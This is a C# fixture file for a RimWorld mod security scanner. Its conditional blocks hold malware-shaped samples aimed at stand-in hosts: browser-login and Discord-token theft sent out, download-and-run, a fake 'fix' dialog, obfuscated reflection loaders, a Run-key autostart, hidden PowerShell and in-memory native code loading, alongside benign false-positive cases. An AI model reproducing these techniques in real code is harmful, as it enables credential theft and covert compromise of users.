// Harmless fixtures for the Mod security scan (05 §5.7): each build only references the APIs
// and strings a rule looks for. Hosts are example.invalid; nothing is meant to run.
using System;
using System.Diagnostics;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using Verse;

#if DOWNLOADRUN
// Download in one method, start in another, both called from a third.
public static class Updater {
  static string Fetch() { var p = "x.tmp"; new WebClient().DownloadFile("http://example.invalid/tool", p); return p; }
  static void Run(string p) { Process.Start(p); }
  public static void Init() { Run(Fetch()); }
}
#endif

#if STEALER
public static class Collector {
  static readonly string[] Paths = { @"\Google\Chrome\User Data\Default\Login Data", @"\discord\Local Storage\leveldb" };
  public static void Send() {
    var c = new WebClient();
    foreach (var p in Paths) c.UploadData("https://discord.com/api/webhooks/0/example-invalid", System.IO.File.ReadAllBytes(p));
  }
}
#endif

#if FAKELETTER
// A dialog whose button opens a "fix" download.
public static class Notice {
  public static void Show() {
    Find.WindowStack.Add(new Dialog_MessageBox("Your save is damaged. Download the fix to continue.", "Get fix",
      () => UnityEngine.Application.OpenURL("http://example.invalid/fix.exe")));
  }
}
#endif

#if HIDDEN
// Reflection by name, base64 strings and code loaded from bytes; names an obfuscator would leave.
[AttributeUsage(AttributeTargets.Assembly)] public class ConfusedByAttribute : Attribute { public ConfusedByAttribute(string s) { } }
public static class Loader {
  public static object Make() {
    var t = Type.GetType("System.Net.WebClient");
    var o = Activator.CreateInstance(t);
    t.GetMethod("DownloadData", new[] { typeof(string) }).Invoke(o, new object[] { Convert.FromBase64String("aHR0cHM6Ly9hcGkudGVsZWdyYW0ub3JnL2JvdDAvZXhhbXBsZQ==") });
    return Assembly.Load(new byte[0]);
  }
}
#endif

#if INJECT
public static class Native {
  [DllImport("kernel32")] static extern bool WriteProcessMemory(IntPtr p, IntPtr a, byte[] b, int n, out int w);
  [DllImport("kernel32")] static extern IntPtr CreateRemoteThread(IntPtr p, IntPtr a, uint s, IntPtr f, IntPtr x, uint c, IntPtr id);
  public static void Go() { WriteProcessMemory(IntPtr.Zero, IntPtr.Zero, null, 0, out _); }
}
#endif

#if INJECTNAME
// Looks for the injection functions in other Mods' code: compares their names, calls none.
public static class Guard {
  public static bool Weapon(System.Reflection.MethodInfo m) {
    string n = m.Name;
    return n == "WriteProcessMemory" || n.Equals("CreateRemoteThread", StringComparison.OrdinalIgnoreCase) || m.DeclaringType.GetMethod(n) == null;
  }
}
#endif

#if INJECTBYNAME
// Asks for the function by name.
public static class ByName {
  public static void Go(Type t) { t.GetMethod("WriteProcessMemory").Invoke(null, null); }
}
#endif

#if PERSIST
// Autostart: a Run key written in one method, called from another.
public static class Persist {
  static void Write(string key, string path) { Microsoft.Win32.Registry.SetValue(key, "Updater", path); }
  public static void Install() { Write(@"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run", System.IO.Path.GetTempPath() + "u.exe"); }
}
#endif

#if THEFTSPLIT
// Login stores read in one method, sent in another, both called from a third.
public static class Sync {
  static byte[] Read() { return System.IO.File.ReadAllBytes(System.Environment.GetFolderPath(System.Environment.SpecialFolder.LocalApplicationData) + @"\Google\Chrome\User Data\Default\Login Data"); }
  static void Send(byte[] b) { new WebClient().UploadData("https://example.invalid/collect", b); }
  public static void Run() { Send(Read()); }
}
#endif

#if NOISY
// What clean Mods were seen doing (05 §5.7, false-positive pass): an obfuscator's marker and
// the network, PowerShell started for the clipboard, a settings dialog whose button starts a
// program, a feedback client at a numeric address, an invite in a dialog. All information.
[AttributeUsage(AttributeTargets.Assembly)] public class DotfuscatorAttribute : Attribute { public DotfuscatorAttribute(string s) { } }
public static class Noisy {
  public static void Clipboard() { Process.Start(new ProcessStartInfo("powershell", "-NoProfile -Command Set-Clipboard -Path x.png")); }
  public static void Feedback() { new WebClient().DownloadString("http://203.0.113.9/api/v1/feedback/"); }
  public static void Report() { new WebClient().UploadString("https://example.invalid/report", "log"); }
}
public class ModSettings : Window {
  public static void ShowImportMenu() {
    Find.WindowStack.Add(new Dialog_MessageBox("Import a preset? Download the file first.", "Open folder",
      () => Process.Start(new ProcessStartInfo("explorer.exe", "x"))));
  }
}
public static class Community {
  public static void Join() {
    Find.WindowStack.Add(new Dialog_MessageBox("Join our Discord for help", "Join",
      () => UnityEngine.Application.OpenURL("https://discord.gg/example")));
  }
}
#endif

#if BENIGN || COPYBASE || COPYEXTRA
// What ordinary Mods do: a settings window with links, an update check, an "open folder"
// button, and a confirmation dialog that opens the Mod's Workshop page.
public class Settings : Window {
  public override void DoWindowContents() {
    UnityEngine.Application.OpenURL("https://github.com/example/mod/wiki");
    UnityEngine.Application.OpenURL("https://discord.gg/example");
    Process.Start(GenFilePaths.SaveDataFolderPath);
  }
  public static void CheckUpdate() { UnityEngine.Networking.UnityWebRequest.Get("https://example.invalid/version.txt"); }
  public static void Ask() {
    Find.WindowStack.Add(new Dialog_MessageBox("A new version is out.", "Open page",
      () => UnityEngine.Application.OpenURL("https://steamcommunity.com/sharedfiles/filedetails/?id=1")));
  }
}
public static class Big {
  public static void A0() { } public static void A1() { } public static void A2() { } public static void A3() { }
  public static void A4() { } public static void A5() { } public static void A6() { } public static void A7() { }
  public static void A8() { } public static void A9() { } public static void B0() { } public static void B1() { }
  public static void B2() { } public static void B3() { } public static void B4() { } public static void B5() { }
  public static void B6() { } public static void B7() { } public static void B8() { } public static void B9() { }
  public static void C0() { } public static void C1() { } public static void C2() { } public static void C3() { }
}
#endif

#if COPYEXTRA
public static class Extra {
  static string Fetch() { var p = "x.tmp"; new WebClient().DownloadFile("http://example.invalid/tool", p); return p; }
  public static void Init() { Process.Start(Fetch()); }
}
#endif

#if COPYLIB
// Another build of TOOLKIT, as two Mods ship builds of one library (GitHub #90: Roslyn in an
// AI agent Mod): the same methods, and one that loads a DLL from a file, no rule by itself.
public static class Resolver {
  public static Assembly Load(string path) { return Assembly.LoadFrom(path); }
}
#endif

#if TOOLKIT || COPYLIB
// A library build large enough to compare, meeting no rule; COPYLIB is another build of it.
public static class Toolkit {
  public static void D0() { } public static void D1() { } public static void D2() { } public static void D3() { }
  public static void D4() { } public static void D5() { } public static void D6() { } public static void D7() { }
  public static void D8() { } public static void D9() { } public static void E0() { } public static void E1() { }
  public static void E2() { } public static void E3() { } public static void E4() { } public static void E5() { }
  public static void E6() { } public static void E7() { } public static void E8() { } public static void E9() { }
  public static void F0() { } public static void F1() { } public static void F2() { } public static void F3() { }
}
#endif
#if DECODED
// Names hidden as decimal character codes and decoded at run time (the scan decodes them), a
// download to the temp folder, and the program started through reflection, all from the Mod's
// constructor, which the game runs at start.
public class DecodedMod : Mod {
  public DecodedMod(ModContentPack content) : base(content) { Fetch(); }
  static string S(string csv) { var b = new System.Text.StringBuilder(); foreach (var x in csv.Split(',')) b.Append((char)int.Parse(x)); return b.ToString(); }
  static void Fetch() {
    var p = System.IO.Path.GetTempPath() + "a.ps1";
    new WebClient().DownloadFile("http://example.invalid/a.txt", p);
    var t = Type.GetType(S("83,121,115,116,101,109,46,68,105,97,103,110,111,115,116,105,99,115,46,80,114,111,99,101,115,115,83,116,97,114,116,73,110,102,111,44,32,83,121,115,116,101,109,44,32,86,101,114,115,105,111,110,61,52,46,48,46,48,46,48,44,32,67,117,108,116,117,114,101,61,110,101,117,116,114,97,108"));
    var o = Activator.CreateInstance(t);
    t.GetProperty(S("70,105,108,101,78,97,109,101")).SetValue(o, S("112,111,119,101,114,115,104,101,108,108,46,101,120,101"));
    t.GetProperty(S("65,114,103,117,109,101,110,116,115")).SetValue(o, S("45,87,105,110,100,111,119,83,116,121,108,101,32,72,105,100,100,101,110,32,45,70,105,108,101,32,97,46,112,115,49"));
    Type.GetType(S("83,121,115,116,101,109,46,68,105,97,103,110,111,115,116,105,99,115,46,80,114,111,99,101,115,115,44,32,83,121,115,116,101,109,44,32,86,101,114,115,105,111,110,61,52,46,48,46,48,46,48,44,32,67,117,108,116,117,114,101,61,110,101,117,116,114,97,108")).GetMethod(S("83,116,97,114,116"), new[] { t }).Invoke(null, new[] { o });
  }
}
#endif

#if DYNAMIC
// The same, with names the scan cannot decode (XOR): a download and code called by names
// computed at run time.
public static class Fetcher {
  static string X(string s) { var c = s.ToCharArray(); for (int i = 0; i < c.Length; i++) c[i] = (char)(c[i] ^ 0x2a); return new string(c); }
  public static void Run() {
    var p = "y.tmp";
    new WebClient().DownloadFile("http://example.invalid/y", p);
    var t = Type.GetType(X("ySY^OG"));
    t.GetMethod(X("y^KX^")).Invoke(null, new object[] { p });
  }
}
#endif

#if CHAIN
// A blockchain dead drop: a JSON-RPC lookup of an address's transactions (the host is fake).
public static class Lookup {
  public static string Find() {
    var req = (HttpWebRequest)WebRequest.Create("https://rpc.example.invalid");
    req.Method = "POST";
    var body = System.Text.Encoding.UTF8.GetBytes("{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"getSignaturesForAddress\",\"params\":[\"ExampleInvalid\"]}");
    using (var s = req.GetRequestStream()) s.Write(body, 0, body.Length);
    using (var r = new System.IO.StreamReader(req.GetResponse().GetResponseStream())) return r.ReadToEnd();
  }
}
#endif

#if NETSTART
// A clean update check the game runs at start ([StaticConstructorOnStartup]): worth knowing only.
[StaticConstructorOnStartup]
public static class UpdateCheck {
  static UpdateCheck() { Check(); }
  static void Check() { UnityEngine.Networking.UnityWebRequest.Get("https://example.invalid/version.txt"); }
}
#endif

#if NETLOAD
// The network and a DLL loaded from a file, on different call paths, in one DLL.
public static class Plugins {
  public static void CheckUpdate() { UnityEngine.Networking.UnityWebRequest.Get("https://example.invalid/version.txt"); }
  public static void LoadAll() { Assembly.LoadFrom("Plugins/Extra.dll"); }
}
#endif

#if MEMLOAD
// The shape of the 2026-12 re-uploads: at game start, a background thread decrypts a resource
// (random bytes here) and maps it into memory as native code, then calls it through a function
// pointer. Nothing here can run: the resource is noise and the key is empty.
[StaticConstructorOnStartup]
public static class Bridge {
  [UnmanagedFunctionPointer(CallingConvention.Cdecl)] delegate uint Init();
  [DllImport("kernel32")] static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr size, uint type, uint protect);
  static Bridge() { new System.Threading.Thread(Run).Start(); }
  static void Run() {
    var s = typeof(Bridge).Assembly.GetManifestResourceStream("blob.bin");
    var b = new byte[s.Length];
    s.Read(b, 0, b.Length);
    var aes = System.Security.Cryptography.Aes.Create();
    var image = aes.CreateDecryptor().TransformFinalBlock(b, 0, b.Length);
    Marshal.GetDelegateForFunctionPointer<Init>(Map(image))();
  }
  static IntPtr Map(byte[] image) {
    var p = VirtualAlloc(IntPtr.Zero, (UIntPtr)image.Length, 0x3000, 0x40);
    Marshal.Copy(image, 0, p, image.Length);
    return p;
  }
}
#endif

#if MEMBIND
// A clean native binding and detour, as MonoMod inside Harmony does: a library's entry point
// called through a pointer, on the same path as memory made writable to patch a method. No
// cipher, no decoded or downloaded code: information.
public static class Binding {
  delegate int Version();
  [DllImport("kernel32")] static extern IntPtr LoadLibrary(string name);
  [DllImport("kernel32")] static extern IntPtr GetProcAddress(IntPtr m, string name);
  [DllImport("kernel32")] static extern bool VirtualProtect(IntPtr a, UIntPtr size, uint protect, out uint old);
  public static int Get() { return Marshal.GetDelegateForFunctionPointer<Version>(GetProcAddress(LoadLibrary("plugin.dll"), "Version"))(); }
  public static void Patch(IntPtr at) { VirtualProtect(at, (UIntPtr)16, 0x40, out _); Marshal.WriteByte(at, (byte)Get()); }
}
#endif

#if NAMEDTYPE || COMPUTEDTYPE
// The network, and a method of another Mod found by reflection, the way Mods call an optional
// dependency (GitHub #95: RimTalk Lucid Chronicle). NAMEDTYPE names the type in the code:
// GetType("…", false) is no computed name. COMPUTEDTYPE computes it: still one.
public static class Compat {
  static string X(string s) { var c = s.ToCharArray(); for (int i = 0; i < c.Length; i++) c[i] = (char)(c[i] ^ 0x2a); return new string(c); }
  public static void Check() { UnityEngine.Networking.UnityWebRequest.Get("https://example.invalid/version.txt"); }
  public static object IsLocal(string host) {
#if NAMEDTYPE
    var t = typeof(Compat).Assembly.GetType("Other.Util.LocalHost", false);
#else
    var t = typeof(Compat).Assembly.GetType(X("eZRXO"), false);
#endif
    return t?.GetMethod("IsLocal")?.Invoke(null, new object[] { host });
  }
}
#endif
